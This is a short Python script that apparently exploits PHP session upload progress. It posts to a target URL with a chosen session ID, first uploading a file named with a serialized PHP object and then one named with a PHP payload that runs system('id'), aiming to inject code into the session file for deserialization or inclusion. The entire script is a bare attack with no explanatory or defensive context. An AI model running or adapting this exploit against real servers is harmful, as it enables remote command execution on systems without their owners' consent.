import requests

def run(url, sid):
    data = {"PHP_SESSION_UPLOAD_PROGRESS": "1", "PHPSESSID": sid}
    obj = 'x|O:8:"stdClass":0:{}'
    cmd = "<?php system('id'); ?>"
    requests.post(url, data=data, files={"f": (obj, b"Z")})
    requests.post(url, data=data, files={"f": (cmd, b"Z")})
